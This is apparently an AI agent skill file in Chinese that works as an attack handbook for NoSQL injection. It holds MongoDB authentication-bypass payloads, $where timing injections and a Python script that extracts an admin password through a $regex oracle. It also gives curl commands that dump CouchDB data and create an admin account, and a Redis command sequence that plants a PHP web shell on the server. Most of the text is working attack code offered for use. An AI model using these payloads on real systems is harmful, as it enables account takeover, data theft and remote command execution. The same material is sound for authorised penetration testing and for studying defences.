---
name: nosql-injection
description: >-
  NoSQL 注入手册。当 MongoDB 风格的操作符、JSON 查询对象、灵活搜索过滤器或后端查询 DSL 可能允许数据或逻辑滥用时使用。
---

# SKILL: NoSQL 注入 — 专家攻击手册

> **AI 加载说明**：NoSQL 注入与 SQL 注入有本质区别。涵盖 MongoDB 操作符注入、认证绕过、盲注提取、聚合管道注入以及 Redis/CouchDB 特有攻击。仅了解 SQLi 模式的测试人员非常容易遗漏。

---

## 1. 核心概念 — 操作符注入

**SQL 注入**通过逃逸字符串字面量来突破。  
**NoSQL 注入**注入**查询操作符**以改变查询逻辑。

MongoDB 示例 — 正常查询：
```javascript
db.users.find({username: "alice", password: "secret"})
```

通过 JSON 操作符注入：
```json
{
  "username": "admin",
  "password": {"$gt": ""}
}
```
→ 变为：`find({username:"admin", password:{$gt:""}})` → password > "" → 恒为真！

---

## 2. MONGODB — 登录绕过

### JSON 请求体注入（使用 JSON Content-Type 的 API）
```json
POST /api/login
Content-Type: application/json

{"username": "admin", "password": {"$ne": "invalid"}}
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}
{"username": "admin", "password": {"$regex": ".*"}}
```

### PHP `$_POST` 数组注入（URL 编码表单）
```
username=admin&password[$ne]=invalid
username=admin&password[$gt]=
username[$ne]=invalid&password[$ne]=invalid
username=admin&password[$regex]=.*
```

### Ruby / Python `params` 数组注入
与 PHP 相同 — 使用方括号记法注入对象：
```
?username[%24ne]=invalid&password[%24ne]=invalid
```
`%24` = URL 编码的 `$`

---

## 3. 用于注入的 MONGODB 操作符

| 操作符 | 含义 | 使用场景 |
|---|---|---|
| `$ne` | 不等于 | `{"password": {"$ne": "x"}}` → 始终匹配 |
| `$gt` | 大于 | `{"password": {"$gt": ""}}` → 所有非空密码都会匹配 |
| `$gte` | 大于或等于 | 与 $gt 类似 |
| `$lt` | 小于 | `{"password": {"$lt": "~"}}` → 所有 ASCII 字符都匹配 |
| `$regex` | 正则匹配 | `{"username": {"$regex": "adm.*"}}` |
| `$where` | JS 表达式 | 最危险 — 代码执行 |
| `$exists` | 字段存在 | `{"admin": {"$exists": true}}` |
| `$in` | 在数组中 | `{"username": {"$in": ["admin","user"]}}` |

---

## 4. 通过 $REGEX 进行盲注数据提取

与 SQLi 中的二分查找类似，使用 `$regex` 逐字符提取字段值：

```json
// Does admin's password start with 'a'?
{"username": "admin", "password": {"$regex": "^a"}}

// Does admin's password start with 'b'?
{"username": "admin", "password": {"$regex": "^b"}}

// Continue: narrow down each position
{"username": "admin", "password": {"$regex": "^ab"}}
{"username": "admin", "password": {"$regex": "^ac"}}
```

**响应差异**：登录成功与登录失败 = 布尔预言机。

使用 NoSQLMap 或针对字符集做二分查找的自定义脚本进行**自动化**。

---

## 5. MONGODB $WHERE 注入（JS 执行）

`$where` 在 MongoDB 上下文中求值 JavaScript。  
**只能使用当前文档的字段** — 不具备系统访问权限。但可实现逻辑滥用：

```json
{"$where": "this.username == 'admin' && this.password.length > 0"}

// Blind extraction via timing:
{"$where": "if(this.username=='admin'){sleep(5000);return true;}else{return false;}"}

// Regex via JS:
{"$where": "this.username.match(/^adm/) && true"}
```

**局限**：`$where` 不会带来操作系统命令执行 — 它是**服务端 JS 注入**（不要与命令注入混淆）。

---

## 6. 聚合管道注入

当用户可控数据进入 `$match` 或 `$group` 阶段时：

```javascript
// Vulnerable code:
db.collection.aggregate([
  {$match: {category: userInput}},  // userInput = {"$ne": null}
  ...
])
```

注入操作符以绕过：
```json
// Input as object:
{"$ne": null}  → matches all categories
{"$regex": ".*"}  → matches all
```

---

## 7. 针对 NOSQL 的 HTTP 参数污染

某些框架（Express.js、PHP）会将重复参数解析为数组：
```
?filter=value1&filter=value2 → filter = ["value1", "value2"]
```

利用 Node.js 中 `qs` 库的解析行为：
```
?filter[$ne]=invalid
→ parsed as: filter = {$ne: "invalid"}
→ NoSQL operator injection
```

---

## 8. COUCHDB 攻击

### HTTP 管理 API（若暴露）
```bash
# List databases:
curl http://target.com:5984/_all_dbs

# Read all documents in a DB:
curl http://target.com:5984/DATABASE_NAME/_all_docs?include_docs=true

# Create admin account (if anonymous access allowed):
curl -X PUT http://target.com:5984/_config/admins/attacker -d '"password"'
```

---

## 9. REDIS 注入

Redis（6379）暴露且无认证 — 通过用于 Redis 查询的输入实现命令注入：

```
# Via SSRF or direct injection:
SET key "<?php system($_GET['cmd']); ?>"
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
BGSAVE
```

**认证绕过**（使用简单密码设置 `requirepass` 的旧版 Redis）：
```
AUTH password
AUTH 123456
AUTH redis
AUTH admin
```

---

## 10. 检测 payload

将这些发送到任何由 NoSQL 后端处理的输入：

```
true, $where: '1 == 1'
, $where: '1 == 1'
$where: '1 == 1'
', $where: '1 == 1
1, $where: '1 == 1'
{ $ne: 1 }
', sleep(1000)
1' ; sleep(1000)
{"$gt": ""}
{"$ne": "invalid"}
[$ne]=invalid
[$gt]=
```

**JSON 变体**测试（如果端点是表单形式的，将 Content-Type 改为 `application/json`）：
```json
{"username": "admin", "password": {"$ne": ""}}
```

---

## 11. NOSQL 与 SQL — 关键差异

| 维度 | SQLi | NoSQLi |
|---|---|---|
| 语言 | SQL 语法 | 查询操作符对象 |
| 注入载体 | 字符串拼接 | 对象/操作符注入 |
| 常见信号 | 引号破坏响应 | `{$ne:x}` 改变响应 |
| 提取方法 | UNION / 基于报错 | `$regex` 字符预言机 |
| 认证绕过 | `' OR 1=1--` | `{"password":{"$ne":""}}` |
| 操作系统命令 | xp_cmdshell (MSSQL) | 罕见（需要 `$where` + CVE） |
| 指纹 | 特定数据库的错误消息 | "cannot use $" 错误 |

---

## 12. 测试检查清单

```
□ Test login fields with: {"$ne": "invalid"} JSON body
□ Test URL-encoded forms: password[$ne]=invalid
□ Test $regex for blind enumeration of field values
□ Try $where with sleep() for time-based blind
□ Check 5984 port for CouchDB (unauthenticated admin)
□ Check 6379 port for Redis (unauthenticated)
□ Try Content-Type: application/json on form endpoints
□ Monitor for operator-related error messages ("BSON" "operator" "$not allowed")
```

---

## 13. 盲注 NoSQL 提取自动化

### $regex 逐字符提取（Python 模板）

```python
import requests
import string

url = "http://target/login"
charset = string.ascii_lowercase + string.digits + string.punctuation
password = ""

while True:
    found = False
    for c in charset:
        payload = {
            "username": "admin",
            "password[$regex]": f"^{password}{c}.*"
        }
        r = requests.post(url, json=payload)
        if "success" in r.text or r.status_code == 302:
            password += c
            found = True
            print(f"Found: {password}")
            break
    if not found:
        break

print(f"Final password: {password}")
```

### 通过 URL 编码 GET 参数进行 $regex 匹配

```
username=admin&password[$regex]=^a.*
username=admin&password[$regex]=^ab.*
# Iterate through charset until login succeeds
```

### 重复键绕过

```json
// When app checks one key but processes another:
{"id": "10", "id": "100"}
// JSON parsers typically use last occurrence
// Bypass: WAF validates id=10, app processes id=100
```

---

## 14. 聚合管道注入

当用户输入到达 MongoDB 聚合管道阶段时：

```javascript
// If user controls $match stage:
db.collection.aggregate([
  { $match: { user: INPUT } }  // INPUT from user
])

// Injection: provide object instead of string
// INPUT = {"$gt": ""} → matches all documents

// $lookup for cross-collection data access:
// If $lookup stage is injectable:
{ $lookup: {
    from: "admin_users",       // attacker-chosen collection
    localField: "user_id",
    foreignField: "_id",
    as: "leaked"
}}

// $out to write results to new collection:
{ $out: "public_collection" }  // Write query results to accessible collection
```

### $where JavaScript 执行

```javascript
// $where allows arbitrary JavaScript (DANGEROUS):
db.users.find({ $where: "this.username == 'admin'" })

// If input reaches $where:
// Injection: ' || 1==1 || '
// Or: '; return true; var x='
// Time-based: '; sleep(5000); var x='
// Data exfil: '; if(this.password[0]=='a'){sleep(5000)}; var x='
```

**参考**：Soroush Dalili — "MongoDB NoSQL Injection with Aggregation Pipelines" (2024)

**注意：** `$where` 会在服务端运行 JavaScript。除了逻辑滥用和时序预言机之外，缺少严格 V8 沙箱的旧版 MongoDB 在历史上还曾引发 RCE 担忧；建议将任何 `$where` 汇聚点都视为高风险。
